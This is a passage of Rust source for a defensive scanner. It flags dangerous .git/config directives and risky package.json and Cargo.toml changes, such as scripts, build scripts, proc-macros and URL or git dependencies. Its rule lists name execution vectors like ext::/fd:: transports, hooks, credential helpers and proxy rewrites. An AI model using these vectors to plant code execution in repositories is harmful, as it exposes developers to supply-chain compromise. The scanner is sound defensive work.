use serde::Deserialize;
use serde::de::{self, Deserializer, MapAccess, SeqAccess, Visitor};
use std::collections::BTreeMap;
use std::fmt;

/// A dangerous configuration directive detected inside `.git/config*`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct GitConfigFinding {
    pub line: usize,
    pub full_key: String,
    pub value: String,
    pub reason: String,
}

/// Result of strictly inspecting a `.git/config*` file.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct GitConfigAnalysis {
    pub dangerous_keys: Vec<GitConfigFinding>,
    pub parse_errors: Vec<String>,
}

impl GitConfigAnalysis {
    /// Returns true if any dangerous Git directives or parse errors were found.
    pub fn has_findings(&self) -> bool {
        !self.dangerous_keys.is_empty() || !self.parse_errors.is_empty()
    }

    /// Formats a compact human-readable summary for quarantine reasons and diffs.
    pub fn summary(&self) -> String {
        let mut parts = Vec::new();
        if !self.dangerous_keys.is_empty() {
            let keys: Vec<String> = self
                .dangerous_keys
                .iter()
                .map(|f| format!("{} (line {})", f.full_key, f.line))
                .collect();
            parts.push(format!("dangerous git config keys: {}", keys.join(", ")));
        }
        if !self.parse_errors.is_empty() {
            parts.push(format!("parse errors: {}", self.parse_errors.join("; ")));
        }
        parts.join("; ")
    }
}

/// Strict Git INI config parser inspecting deferred-execution directives.
///
/// Handles:
/// - Quoted subsections (`[filter "evil"]`, `[includeIf "gitdir:..."]`) with `\"` / `\\` escapes
/// - Legacy dot subsections (`[filter.evil]`)
/// - Inline `#` and `;` comments outside double quotes
/// - Same-line keys after `[section]` headers (`[core] fsmonitor = ...`)
/// - Backslash line continuations
/// - Case-insensitive section and key names
/// - Fail-closed parse error reporting on malformed headers, unclosed quotes, or stray keys
pub fn inspect_git_config(input: &str) -> GitConfigAnalysis {
    let mut analysis = GitConfigAnalysis::default();
    let stripped = input.strip_prefix('\u{feff}').unwrap_or(input);

    // Combine physical lines that end with an odd number of trailing backslashes (line continuation).
    let logical_lines = collect_logical_ini_lines(stripped);

    let mut current_section: Option<(String, Option<String>)> = None;

    for (line_num, raw_line) in logical_lines {
        let mut rest = raw_line.trim();
        if rest.is_empty() || rest.starts_with('#') || rest.starts_with(';') {
            continue;
        }

        // Handle one or more `[section]` headers, possibly followed by a key on the same line.
        while rest.starts_with('[') {
            match parse_git_section_header(rest) {
                Ok((sec, sub, remaining)) => {
                    current_section = Some((sec, sub));
                    rest = remaining.trim();
                    if rest.is_empty() || rest.starts_with('#') || rest.starts_with(';') {
                        rest = "";
                        break;
                    }
                }
                Err(err) => {
                    analysis
                        .parse_errors
                        .push(format!("line {line_num}: {err}"));
                    rest = "";
                    break;
                }
            }
        }

        if rest.is_empty() {
            continue;
        }

        let Some((ref section, ref subsection)) = current_section else {
            analysis.parse_errors.push(format!(
                "line {line_num}: directive outside of any [section] header"
            ));
            continue;
        };

        match parse_git_key_value(rest) {
            Ok((key, value)) => {
                if let Some((full_key, reason)) =
                    classify_git_config_key(section, subsection.as_deref(), &key, &value)
                {
                    analysis.dangerous_keys.push(GitConfigFinding {
                        line: line_num,
                        full_key,
                        value,
                        reason,
                    });
                }
            }
            Err(err) => {
                analysis
                    .parse_errors
                    .push(format!("line {line_num}: {err}"));
            }
        }
    }

    analysis
}

fn collect_logical_ini_lines(input: &str) -> Vec<(usize, String)> {
    let mut out = Vec::new();
    let mut current = String::new();
    let mut start_line = 1usize;
    let mut in_continuation = false;
    let mut in_quotes = false;

    for (idx, raw) in input.lines().enumerate() {
        let line_no = idx + 1;
        let line = raw.strip_suffix('\r').unwrap_or(raw);
        if !in_continuation {
            start_line = line_no;
            current.clear();
            in_quotes = false;
        }
        if line_has_uncommented_continuation(line, &mut in_quotes) {
            current.push_str(&line[..line.len() - 1]);
            in_continuation = true;
        } else {
            current.push_str(line);
            out.push((start_line, std::mem::take(&mut current)));
            in_continuation = false;
            in_quotes = false;
        }
    }
    if in_continuation {
        out.push((start_line, current));
    }
    out
}

/// Scans a physical Git INI line tracking double-quote and comment state.
/// Returns `true` ONLY if the line ends with an unescaped `\` that does NOT occur
/// inside a `#` or `;` comment (matching real `git config` behavior).
fn line_has_uncommented_continuation(line: &str, in_quotes: &mut bool) -> bool {
    let bytes = line.as_bytes();
    let mut escaped = false;
    let mut i = 0usize;

    while i < bytes.len() {
        let b = bytes[i];
        if escaped {
            escaped = false;
            i += 1;
            continue;
        }
        if b == b'\\' {
            if i + 1 == bytes.len() {
                return true;
            }
            escaped = true;
            i += 1;
            continue;
        }
        if b == b'"' {
            *in_quotes = !*in_quotes;
        } else if !*in_quotes && (b == b'#' || b == b';') {
            // Comment runs to end of physical line; trailing `\` inside comment NEVER continues.
            return false;
        }
        i += 1;
    }
    false
}

fn parse_git_section_header(line: &str) -> Result<(String, Option<String>, &str), String> {
    let bytes = line.as_bytes();
    if bytes.first() != Some(&b'[') {
        return Err("expected '[' at start of section header".into());
    }
    let mut i = 1usize;
    let sec_start = i;
    while i < bytes.len() && (bytes[i].is_ascii_alphanumeric() || bytes[i] == b'-') {
        i += 1;
    }
    if i == sec_start {
        return Err("empty section name".into());
    }
    let section = line[sec_start..i].to_ascii_lowercase();

    // Case 1: `[section]`
    if i < bytes.len() && bytes[i] == b']' {
        return Ok((section, None, &line[i + 1..]));
    }

    // Case 2: legacy dot syntax `[section.subsection]`
    if i < bytes.len() && bytes[i] == b'.' {
        i += 1;
        let sub_start = i;
        while i < bytes.len() && bytes[i] != b']' {
            if bytes[i] == b'\n' || bytes[i] == b'\r' {
                return Err("unclosed legacy section header".into());
            }
            i += 1;
        }
        if i >= bytes.len() || bytes[i] != b']' {
            return Err("missing closing ']' in section header".into());
        }
        let sub = line[sub_start..i].trim().to_ascii_lowercase();
        if sub.is_empty() {
            return Err("empty legacy subsection name".into());
        }
        return Ok((section, Some(sub), &line[i + 1..]));
    }

    // Case 3: `[section "subsection"]`
    if i < bytes.len() && (bytes[i] == b' ' || bytes[i] == b'\t') {
        while i < bytes.len() && (bytes[i] == b' ' || bytes[i] == b'\t') {
            i += 1;
        }
        if i >= bytes.len() || bytes[i] != b'"' {
            return Err("expected quoted subsection after whitespace in section header".into());
        }
        i += 1; // skip opening quote
        let mut sub = String::new();
        let mut closed = false;
        let chars_str = &line[i..];
        let mut iter = chars_str.char_indices();
        while let Some((offset, ch)) = iter.next() {
            match ch {
                '\\' => match iter.next() {
                    Some((_, escaped)) => sub.push(escaped),
                    None => return Err("dangling escape in subsection name".into()),
                },
                '"' => {
                    i += offset + 1;
                    closed = true;
                    break;
                }
                _ => sub.push(ch),
            }
        }
        if !closed {
            return Err("unclosed quote in subsection name".into());
        }
        if i >= bytes.len() || bytes[i] != b']' {
            return Err("expected ']' immediately after quoted subsection".into());
        }
        return Ok((section, Some(sub), &line[i + 1..]));
    }

    Err("malformed section header".into())
}

fn parse_git_key_value(line: &str) -> Result<(String, String), String> {
    let bytes = line.as_bytes();
    if bytes.is_empty() || !bytes[0].is_ascii_alphabetic() {
        return Err("git config key must start with an ASCII letter".into());
    }
    let mut i = 0usize;
    while i < bytes.len() && (bytes[i].is_ascii_alphanumeric() || bytes[i] == b'-') {
        i += 1;
    }
    let key = line[..i].to_ascii_lowercase();

    while i < bytes.len() && (bytes[i] == b' ' || bytes[i] == b'\t') {
        i += 1;
    }

    if i >= bytes.len() || bytes[i] == b'#' || bytes[i] == b';' {
        // Bare key without `=` means boolean true in Git config.
        return Ok((key, "true".to_string()));
    }

    if bytes[i] != b'=' {
        return Err(format!("expected '=' after key '{key}'"));
    }
    i += 1; // skip '='

    let raw_val = &line[i..];
    let val = parse_git_value(raw_val)?;
    Ok((key, val))
}

fn parse_git_value(raw: &str) -> Result<String, String> {
    let mut out = String::new();
    let mut in_quotes = false;
    let mut pending_ws = String::new();
    let mut saw_content = false;
    let mut chars = raw.chars().peekable();

    while let Some(ch) = chars.next() {
        if in_quotes {
            match ch {
                '"' => {
                    in_quotes = false;
                    saw_content = true;
                }
                '\\' => match chars.next() {
                    Some('n') => out.push('\n'),
                    Some('t') => out.push('\t'),
                    Some('b') => out.push('\u{0008}'),
                    Some('"') => out.push('"'),
                    Some('\\') => out.push('\\'),
                    Some(other) => {
                        return Err(format!("invalid escape '\\{other}' in quoted value"));
                    }
                    None => return Err("dangling escape inside quoted value".into()),
                },
                other => out.push(other),
            }
        } else {
            match ch {
                '#' | ';' => break, // inline comment outside quotes
                '"' => {
                    if saw_content && !pending_ws.is_empty() {
                        out.push_str(&pending_ws);
                    }
                    pending_ws.clear();
                    in_quotes = true;
                    saw_content = true;
                }
                ' ' | '\t' => {
                    if saw_content {
                        pending_ws.push(ch);
                    }
                }
                '\\' => {
                    if saw_content && !pending_ws.is_empty() {
                        out.push_str(&pending_ws);
                    }
                    pending_ws.clear();
                    saw_content = true;
                    match chars.next() {
                        Some('n') => out.push('\n'),
                        Some('t') => out.push('\t'),
                        Some('b') => out.push('\u{0008}'),
                        Some('"') => out.push('"'),
                        Some('\\') => out.push('\\'),
                        Some(other) => {
                            return Err(format!("invalid escape '\\{other}' in value"));
                        }
                        None => return Err("dangling escape at end of value".into()),
                    }
                }
                other => {
                    if saw_content && !pending_ws.is_empty() {
                        out.push_str(&pending_ws);
                    }
                    pending_ws.clear();
                    saw_content = true;
                    out.push(other);
                }
            }
        }
    }

    if in_quotes {
        return Err("unclosed double quote in value".into());
    }

    Ok(out)
}

fn contains_git_remote_helper_syntax(val: &str) -> bool {
    let lower = val.trim().to_ascii_lowercase();
    lower.contains("::") || lower.starts_with("ext:") || lower.starts_with("fd:")
}

fn classify_git_config_key(
    section: &str,
    subsection: Option<&str>,
    key: &str,
    value: &str,
) -> Option<(String, String)> {
    let full_key = match subsection {
        Some(sub) => format!("{section}.{sub}.{key}"),
        None => format!("{section}.{key}"),
    };

    match (section, key) {
        ("core", "fsmonitor") => Some((
            full_key,
            "executes arbitrary hook/program on git status/diff".into(),
        )),
        ("core", "hookspath") => Some((
            full_key,
            "redirects git hooks directory to arbitrary executable path".into(),
        )),
        ("core", "sshcommand") => Some((
            full_key,
            "executes arbitrary command on git fetch/pull/push".into(),
        )),
        ("core", "pager") => Some((
            full_key,
            "executes arbitrary pager command on git log/diff/show".into(),
        )),
        ("core", "editor") => Some((
            full_key,
            "executes arbitrary editor command on git commit/rebase".into(),
        )),
        ("core", "gitproxy") => Some((
            full_key,
            "executes arbitrary proxy command on git protocol transport".into(),
        )),
        ("core", "askpass") => Some((
            full_key,
            "executes arbitrary credential prompt program".into(),
        )),
        ("core", "worktree") => Some((
            full_key,
            "redirects git worktree root outside repository (can overwrite host files)".into(),
        )),
        ("core", "alternaterefscommand") => Some((
            full_key,
            "executes arbitrary command to advertise alternate refs".into(),
        )),
        ("pager", _) => Some((
            full_key,
            "executes arbitrary per-command pager on git invocation".into(),
        )),
        ("sequence", "editor") => Some((
            full_key,
            "executes arbitrary editor command during interactive rebase".into(),
        )),
        ("credential", "helper" | "askpass") => Some((
            full_key,
            "executes arbitrary credential helper/askpass command".into(),
        )),
        ("filter", "smudge") | ("filter", "clean") | ("filter", "process") => Some((
            full_key,
            "executes arbitrary git filter driver during checkout/add".into(),
        )),
        ("diff", "textconv") | ("diff", "command") | ("diff", "external") => Some((
            full_key,
            "executes arbitrary external diff/textconv command".into(),
        )),
        ("merge", "driver") => Some((full_key, "executes arbitrary merge driver command".into())),
        ("alias", _) => Some((
            full_key,
            "defines git alias (can execute arbitrary shell commands with '!')".into(),
        )),
        ("include", "path") => Some((
            full_key,
            "includes external git config file (can smuggle RCE directives)".into(),
        )),
        ("includeif", "path") => Some((
            full_key,
            "conditionally includes external git config file (can smuggle RCE directives)".into(),
        )),
        ("url", "insteadof" | "pushinsteadof") => {
            if subsection.is_some_and(contains_git_remote_helper_syntax) {
                Some((
                    full_key,
                    "rewrites git URLs to remote-helper/ext::/fd:: transport (RCE)".into(),
                ))
            } else {
                Some((
                    full_key,
                    "rewrites git remote URLs (supply-chain/transport hijack)".into(),
                ))
            }
        }
        ("url", _) if subsection.is_some_and(contains_git_remote_helper_syntax) => Some((
            full_key,
            "configures remote-helper/ext::/fd:: URL transport (RCE)".into(),
        )),
        ("protocol", "allow") => Some((
            full_key,
            "enables restricted git transport protocol (e.g. ext::/fd:: RCE)".into(),
        )),
        ("remote", "url" | "pushurl") if contains_git_remote_helper_syntax(value) => Some((
            full_key,
            "remote URL invokes git remote-helper / ext:: / fd:: transport (RCE)".into(),
        )),
        ("remote", "uploadpack" | "receivepack" | "proxy") => Some((
            full_key,
            "executes arbitrary remote transport helper or proxy command".into(),
        )),
        ("gpg", "program" | "defaultkeycommand") => Some((
            full_key,
            "executes arbitrary GPG/SSH signing or key-lookup command".into(),
        )),
        ("difftool" | "mergetool" | "browser" | "man", "cmd" | "path") => Some((
            full_key,
            "executes arbitrary external tool command/path".into(),
        )),
        ("web", "browser") => Some((
            full_key,
            "executes arbitrary browser command via git web--browse".into(),
        )),
        ("guitool", "cmd") => Some((
            full_key,
            "executes arbitrary command from git gui tool menu".into(),
        )),
        ("gui", "editor") => Some((
            full_key,
            "executes arbitrary editor command from git gui".into(),
        )),
        ("http", "proxy") => Some((
            full_key,
            "redirects git HTTP traffic through attacker-controlled proxy".into(),
        )),
        ("http", "extraheader") => Some((
            full_key,
            "injects custom HTTP header on git network requests".into(),
        )),
        ("sendemail", "sendmailcmd" | "smtpserver" | "tocmd" | "cccmd" | "headercmd") => Some((
            full_key,
            "executes arbitrary send-email command or redirects SMTP server".into(),
        )),
        ("uploadpack", "packobjectshook") => Some((
            full_key,
            "executes arbitrary pack-objects hook command".into(),
        )),
        ("init", "templatedir") => Some((
            full_key,
            "copies arbitrary git hooks/config template directory on git init".into(),
        )),
        _ => None,
    }
}

/// Strictly-parsed JSON value that rejects duplicate keys at every object nesting level.
#[derive(Debug, Clone, PartialEq)]
pub enum StrictJsonValue {
    Null,
    Bool(bool),
    Number(serde_json::Number),
    String(String),
    Array(Vec<StrictJsonValue>),
    Object(BTreeMap<String, StrictJsonValue>),
}

impl StrictJsonValue {
    pub fn as_object(&self) -> Option<&BTreeMap<String, StrictJsonValue>> {
        match self {
            Self::Object(map) => Some(map),
            _ => None,
        }
    }
}

impl<'de> Deserialize<'de> for StrictJsonValue {
    fn deserialize<D>(deserializer: D) -> Result<Self, D::Error>
    where
        D: Deserializer<'de>,
    {
        struct StrictJsonVisitor;

        impl<'de> Visitor<'de> for StrictJsonVisitor {
            type Value = StrictJsonValue;

            fn expecting(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
                formatter.write_str("any valid JSON value without duplicate object keys")
            }

            fn visit_bool<E>(self, v: bool) -> Result<Self::Value, E> {
                Ok(StrictJsonValue::Bool(v))
            }

            fn visit_i64<E>(self, v: i64) -> Result<Self::Value, E> {
                Ok(StrictJsonValue::Number(serde_json::Number::from(v)))
            }

            fn visit_u64<E>(self, v: u64) -> Result<Self::Value, E> {
                Ok(StrictJsonValue::Number(serde_json::Number::from(v)))
            }

            fn visit_f64<E>(self, v: f64) -> Result<Self::Value, E>
            where
                E: de::Error,
            {
                serde_json::Number::from_f64(v)
                    .map(StrictJsonValue::Number)
                    .ok_or_else(|| de::Error::custom("non-finite floating point number in JSON"))
            }

            fn visit_str<E>(self, v: &str) -> Result<Self::Value, E> {
                Ok(StrictJsonValue::String(v.to_owned()))
            }

            fn visit_string<E>(self, v: String) -> Result<Self::Value, E> {
                Ok(StrictJsonValue::String(v))
            }

            fn visit_none<E>(self) -> Result<Self::Value, E> {
                Ok(StrictJsonValue::Null)
            }

            fn visit_unit<E>(self) -> Result<Self::Value, E> {
                Ok(StrictJsonValue::Null)
            }

            fn visit_seq<A>(self, mut seq: A) -> Result<Self::Value, A::Error>
            where
                A: SeqAccess<'de>,
            {
                let mut vec = Vec::new();
                while let Some(elem) = seq.next_element::<StrictJsonValue>()? {
                    vec.push(elem);
                }
                Ok(StrictJsonValue::Array(vec))
            }

            fn visit_map<A>(self, mut map: A) -> Result<Self::Value, A::Error>
            where
                A: MapAccess<'de>,
            {
                let mut entries = BTreeMap::new();
                while let Some((key, value)) = map.next_entry::<String, StrictJsonValue>()? {
                    if entries.contains_key(&key) {
                        return Err(de::Error::custom(format!(
                            "duplicate JSON object key '{key}'"
                        )));
                    }
                    entries.insert(key, value);
                }
                Ok(StrictJsonValue::Object(entries))
            }
        }

        deserializer.deserialize_any(StrictJsonVisitor)
    }
}

/// Parses JSON strictly, rejecting malformed syntax, trailing data, and duplicate keys at any depth.
pub fn parse_strict_json(input: &str) -> Result<StrictJsonValue, String> {
    serde_json::from_str::<StrictJsonValue>(input).map_err(|e| e.to_string())
}

/// Semantic analysis verdict for a manifest diff (`package.json` or `Cargo.toml`).
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ManifestDiffVerdict {
    /// Only benign metadata fields changed (e.g. `description`, `version`, `keywords`).
    Safe,
    /// Deferred-execution or supply-chain fields changed.
    Dangerous(Vec<String>),
    /// Manifest could not be strictly parsed (malformed syntax, invalid UTF-8, duplicate keys) -> fail-closed!
    Malformed(String),
}

/// Semantically analyzes a `package.json` change using a strict duplicate-key-rejecting JSON parser.
///
/// Watched fields:
/// - `scripts` (ANY key added, modified, or removed)
/// - `bin`
/// - `directories.bin`
/// - `gypfile`
/// - `overrides`
/// - `resolutions`
/// - `patchedDependencies`
/// - `packageManager`
/// - `pnpm.overrides` / `pnpm.patchedDependencies`
pub fn analyze_package_json_change(
    before_bytes: Option<&[u8]>,
    after_bytes: Option<&[u8]>,
) -> ManifestDiffVerdict {
    let Some(after_raw) = after_bytes else {
        return ManifestDiffVerdict::Dangerous(vec!["package.json content missing/deleted".into()]);
    };

    let after_str = match std::str::from_utf8(after_raw) {
        Ok(s) => s,
        Err(e) => {
            return ManifestDiffVerdict::Malformed(format!(
                "staged package.json is not valid UTF-8: {e}"
            ));
        }
    };

    let after_val = match parse_strict_json(after_str) {
        Ok(v) => v,
        Err(e) => {
            return ManifestDiffVerdict::Malformed(format!(
                "strict JSON parse failed on staged package.json: {e}"
            ));
        }
    };

    let Some(after_obj) = after_val.as_object() else {
        return ManifestDiffVerdict::Malformed(
            "staged package.json root value must be a JSON object".into(),
        );
    };

    let empty_obj = BTreeMap::new();
    let before_parsed: Option<StrictJsonValue>;
    let before_obj = match before_bytes {
        Some(raw) => {
            let s = match std::str::from_utf8(raw) {
                Ok(s) => s,
                Err(e) => {
                    return ManifestDiffVerdict::Malformed(format!(
                        "baseline package.json is not valid UTF-8: {e}"
                    ));
                }
            };
            let v = match parse_strict_json(s) {
                Ok(v) => v,
                Err(e) => {
                    return ManifestDiffVerdict::Malformed(format!(
                        "strict JSON parse failed on baseline package.json: {e}"
                    ));
                }
            };
            if v.as_object().is_none() {
                return ManifestDiffVerdict::Malformed(
                    "baseline package.json root value is not a JSON object".into(),
                );
            }
            before_parsed = Some(v);
            match before_parsed.as_ref().and_then(StrictJsonValue::as_object) {
                Some(o) => o,
                None => &empty_obj,
            }
        }
        None => &empty_obj,
    };

    let mut findings = Vec::new();

    // 1. `scripts` (ANY key added, modified, or removed, or non-object type)
    let before_scripts = before_obj.get("scripts");
    let after_scripts = after_obj.get("scripts");
    if before_scripts != after_scripts {
        match (
            before_scripts.and_then(StrictJsonValue::as_object),
            after_scripts.and_then(StrictJsonValue::as_object),
        ) {
            (Some(b_map), Some(a_map)) => {
                let mut changed_keys = Vec::new();
                for (k, a_val) in a_map {
                    if b_map.get(k) != Some(a_val) {
                        changed_keys.push(format!("scripts.{k}"));
                    }
                }
                for k in b_map.keys() {
                    if !a_map.contains_key(k) {
                        changed_keys.push(format!("scripts.{k} (removed)"));
                    }
                }
                findings.push(format!(
                    "package.json scripts modified: {}",
                    changed_keys.join(", ")
                ));
            }
            (None, Some(a_map)) if before_scripts.is_none() => {
                let keys: Vec<String> = a_map.keys().map(|k| format!("scripts.{k}")).collect();
                if keys.is_empty() {
                    findings.push("package.json added 'scripts' section".into());
                } else {
                    findings.push(format!("package.json added scripts: {}", keys.join(", ")));
                }
            }
            _ => {
                findings.push("package.json 'scripts' field modified or non-object".into());
            }
        }
    }

    // 2. Top-level dangerous manifest & inline hook/execution fields
    const WATCHED_FIELDS: &[&str] = &[
        "bin",
        "gypfile",
        "overrides",
        "resolutions",
        "patchedDependencies",
        "packageManager",
        "husky",
        "simple-git-hooks",
        "lint-staged",
        "gitHooks",
        "pre-commit",
        "trustedDependencies",
        "jest",
        "eslintConfig",
        "babel",
        "workspaces",
        "pnpm",
    ];
    for &field in WATCHED_FIELDS {
        if before_obj.get(field) != after_obj.get(field) {
            findings.push(format!("package.json field '{field}' changed"));
        }
    }

    // 3. `directories.bin`
    let before_dirs = before_obj.get("directories");
    let after_dirs = after_obj.get("directories");
    if let Some(a_dirs) = after_dirs
        && a_dirs.as_object().is_none()
    {
        findings.push("package.json 'directories' is not an object".into());
    }
    let before_dirs_bin = before_dirs
        .and_then(StrictJsonValue::as_object)
        .and_then(|d| d.get("bin"));
    let after_dirs_bin = after_dirs
        .and_then(StrictJsonValue::as_object)
        .and_then(|d| d.get("bin"));
    if before_dirs_bin != after_dirs_bin {
        findings.push("package.json field 'directories.bin' changed".into());
    }

    // 4. Dependency specifiers across dependencies/devDependencies/optionalDependencies/peerDependencies:
    // Allow pure registry semver ranges; quarantine git+/http(s):/file:/link:/patch:/portal:/npm:/github:/tarball/URL specs.
    const DEP_SECTIONS: &[&str] = &[
        "dependencies",
        "devDependencies",
        "optionalDependencies",
        "peerDependencies",
    ];
    for &section in DEP_SECTIONS {
        let before_sec = before_obj.get(section);
        let after_sec = after_obj.get(section);
        if before_sec == after_sec {
            continue;
        }
        let Some(after_val) = after_sec else {
            continue;
        };
        let Some(after_map) = after_val.as_object() else {
            findings.push(format!("package.json '{section}' is not a JSON object"));
            continue;
        };
        let before_map = before_sec.and_then(StrictJsonValue::as_object);
        for (pkg, spec) in after_map {
            if before_map.and_then(|m| m.get(pkg)) == Some(spec) {
                continue;
            }
            if !is_safe_npm_registry_semver_spec(spec) {
                findings.push(format!(
                    "package.json '{section}.{pkg}' uses non-registry/URL/local/tarball dependency specifier"
                ));
            }
        }
    }

    if findings.is_empty() {
        ManifestDiffVerdict::Safe
    } else {
        ManifestDiffVerdict::Dangerous(findings)
    }
}

fn is_safe_npm_registry_semver_spec(val: &StrictJsonValue) -> bool {
    let StrictJsonValue::String(raw) = val else {
        return false;
    };
    let s = raw.trim();
    if s.is_empty() || s.starts_with('.') {
        return false;
    }
    // Pure registry semver ranges and dist-tags never contain `:`, `/`, `\`, `@`, `?`, `#`,
    // quotes, shell metacharacters, or control characters.
    if !s.chars().all(|c| {
        c.is_ascii_alphanumeric()
            || matches!(
                c,
                '.' | '-' | '_' | '^' | '~' | '>' | '<' | '=' | '*' | '|' | ' ' | '+'
            )
    }) {
        return false;
    }
    let lower = s.to_ascii_lowercase();
    if lower.ends_with(".tgz")
        || lower.ends_with(".tar.gz")
        || lower.ends_with(".tar")
        || lower.ends_with(".zip")
    {
        return false;
    }
    const FORBIDDEN_PREFIXES: &[&str] = &[
        "git+",
        "git:",
        "http:",
        "https:",
        "file:",
        "link:",
        "patch:",
        "portal:",
        "npm:",
        "github:",
        "gitlab:",
        "bitbucket:",
        "workspace:",
    ];
    !FORBIDDEN_PREFIXES.iter().any(|p| lower.starts_with(p))
}

/// Semantically analyzes a `Cargo.toml` change using `toml::Value` (fail-closed on malformed TOML).
///
/// Watched vectors:
/// - `package.build`
/// - `lib.proc-macro` / `lib.proc_macro`
/// - `[patch.*]` (`patch` table)
/// - `[replace]` (`replace` table)
/// - Any dependency adding or changing `path` or `git` across `dependencies`, `dev-dependencies`,
///   `build-dependencies`, `workspace.dependencies`, and `target.*.{dependencies,dev-dependencies,build-dependencies}`
pub fn analyze_cargo_toml_change(
    before_bytes: Option<&[u8]>,
    after_bytes: Option<&[u8]>,
) -> ManifestDiffVerdict {
    let Some(after_raw) = after_bytes else {
        return ManifestDiffVerdict::Dangerous(vec!["Cargo.toml content missing/deleted".into()]);
    };

    let after_str = match std::str::from_utf8(after_raw) {
        Ok(s) => s,
        Err(e) => {
            return ManifestDiffVerdict::Malformed(format!(
                "staged Cargo.toml is not valid UTF-8: {e}"
            ));
        }
    };

    let after_val: toml::Value = match toml::from_str(after_str) {
        Ok(v) => v,
        Err(e) => {
            return ManifestDiffVerdict::Malformed(format!(
                "TOML parse failed on staged Cargo.toml: {e}"
            ));
        }
    };

    let Some(after_tbl) = after_val.as_table() else {
        return ManifestDiffVerdict::Malformed("staged Cargo.toml root is not a table".into());
    };

    let empty_tbl = toml::map::Map::new();
    let before_parsed: Option<toml::Value>;
    let before_tbl = match before_bytes {
        Some(raw) => {
            let s = match std::str::from_utf8(raw) {
                Ok(s) => s,
                Err(e) => {
                    return ManifestDiffVerdict::Malformed(format!(
                        "baseline Cargo.toml is not valid UTF-8: {e}"
                    ));
                }
            };
            let v: toml::Value = match toml::from_str(s) {
                Ok(v) => v,
                Err(e) => {
                    return ManifestDiffVerdict::Malformed(format!(
                        "TOML parse failed on baseline Cargo.toml: {e}"
                    ));
                }
            };
            if v.as_table().is_none() {
                return ManifestDiffVerdict::Malformed(
                    "baseline Cargo.toml root is not a table".into(),
                );
            }
            before_parsed = Some(v);
            match before_parsed.as_ref().and_then(toml::Value::as_table) {
                Some(t) => t,
                None => &empty_tbl,
            }
        }
        None => &empty_tbl,
    };

    let mut findings = Vec::new();

    // 1. `package.build` / `project.build` and `package.metabuild` / `project.metabuild`
    for pkg_table_name in ["package", "project"] {
        if let Some(after_pkg_val) = after_tbl.get(pkg_table_name)
            && after_pkg_val.as_table().is_none()
        {
            findings.push(format!("Cargo.toml '{pkg_table_name}' is not a table"));
            continue;
        }
        for key in ["build", "metabuild"] {
            let before_val = before_tbl
                .get(pkg_table_name)
                .and_then(toml::Value::as_table)
                .and_then(|p| p.get(key));
            let after_val = after_tbl
                .get(pkg_table_name)
                .and_then(toml::Value::as_table)
                .and_then(|p| p.get(key));
            if before_val != after_val {
                findings.push(format!(
                    "Cargo.toml '{pkg_table_name}.{key}' changed (custom build execution)"
                ));
            }
        }
    }

    // 2. `cargo-features` (nightly feature opt-ins such as metabuild/per-package-target)
    if before_tbl.get("cargo-features") != after_tbl.get("cargo-features") {
        findings.push("Cargo.toml 'cargo-features' changed".into());
    }

    // 3. `lib.proc-macro` AND `lib.proc_macro` (simultaneous tuple check + non-table fail-closed)
    if let Some(after_lib) = after_tbl.get("lib")
        && after_lib.as_table().is_none()
    {
        findings.push("Cargo.toml '[lib]' is not a table".into());
    }
    let before_proc_macro = extract_proc_macro_state(before_tbl);
    let after_proc_macro = extract_proc_macro_state(after_tbl);
    if before_proc_macro != after_proc_macro {
        findings.push("Cargo.toml 'lib.proc-macro' changed (compile-time code execution)".into());
    }

    // 4. `[patch.*]`
    if before_tbl.get("patch") != after_tbl.get("patch") {
        findings.push("Cargo.toml '[patch]' section changed".into());
    }

    // 5. `[replace]`
    if before_tbl.get("replace") != after_tbl.get("replace") {
        findings.push("Cargo.toml '[replace]' section changed".into());
    }

    // 6. ANY change in `build-dependencies` / `build_dependencies` (root or `target.*`)
    for build_sec in ["build-dependencies", "build_dependencies"] {
        if before_tbl.get(build_sec) != after_tbl.get(build_sec) {
            findings.push(format!(
                "Cargo.toml '[{build_sec}]' changed (compile-time build-script dependency)"
            ));
        }
    }
    let before_target_build_deps = collect_target_build_deps(before_tbl);
    let after_target_build_deps = collect_target_build_deps(after_tbl);
    if before_target_build_deps != after_target_build_deps {
        findings.push(
            "Cargo.toml 'target.*.build-dependencies' changed (compile-time build-script dependency)"
                .into(),
        );
    }

    // Fail-closed if any dependency/workspace/target table was replaced with a non-table value.
    for sec in [
        "dependencies",
        "dev-dependencies",
        "dev_dependencies",
        "workspace",
        "target",
    ] {
        if let Some(v) = after_tbl.get(sec)
            && v.as_table().is_none()
        {
            findings.push(format!("Cargo.toml '[{sec}]' is not a table"));
        }
    }
    if let Some(ws_deps) = after_tbl
        .get("workspace")
        .and_then(toml::Value::as_table)
        .and_then(|w| w.get("dependencies"))
        && ws_deps.as_table().is_none()
    {
        findings.push("Cargo.toml '[workspace.dependencies]' is not a table".into());
    }

    // 7. Dependencies adding or modifying `path`, `git`, `rev`, `branch`, `tag`, `registry`,
    //    `registry-index`, `package`, or `workspace` across root, underscore aliases,
    //    `workspace.dependencies`, and `target.*`.
    let before_deps = collect_watched_cargo_deps(before_tbl);
    let after_deps = collect_watched_cargo_deps(after_tbl);
    for (dep_key, after_spec) in &after_deps {
        if before_deps.get(dep_key) != Some(after_spec) {
            findings.push(format!(
                "Cargo.toml dependency '{dep_key}' added or modified sensitive source/hook fields"
            ));
        }
    }

    if findings.is_empty() {
        ManifestDiffVerdict::Safe
    } else {
        ManifestDiffVerdict::Dangerous(findings)
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct ProcMacroState {
    hyphen: Option<String>,
    underscore: Option<String>,
    active_lib_path: Option<String>,
}

fn extract_proc_macro_state(tbl: &toml::map::Map<String, toml::Value>) -> ProcMacroState {
    let Some(lib) = tbl.get("lib").and_then(toml::Value::as_table) else {
        return ProcMacroState {
            hyphen: None,
            underscore: None,
            active_lib_path: None,
        };
    };
    let hyphen_val = lib.get("proc-macro");
    let underscore_val = lib.get("proc_macro");
    let is_active = hyphen_val.is_some_and(|v| v.as_bool() != Some(false))
        || underscore_val.is_some_and(|v| v.as_bool() != Some(false));
    ProcMacroState {
        hyphen: hyphen_val.map(toml::Value::to_string),
        underscore: underscore_val.map(toml::Value::to_string),
        active_lib_path: if is_active {
            lib.get("path").map(toml::Value::to_string)
        } else {
            None
        },
    }
}

fn collect_target_build_deps(
    tbl: &toml::map::Map<String, toml::Value>,
) -> BTreeMap<String, String> {
    let mut out = BTreeMap::new();
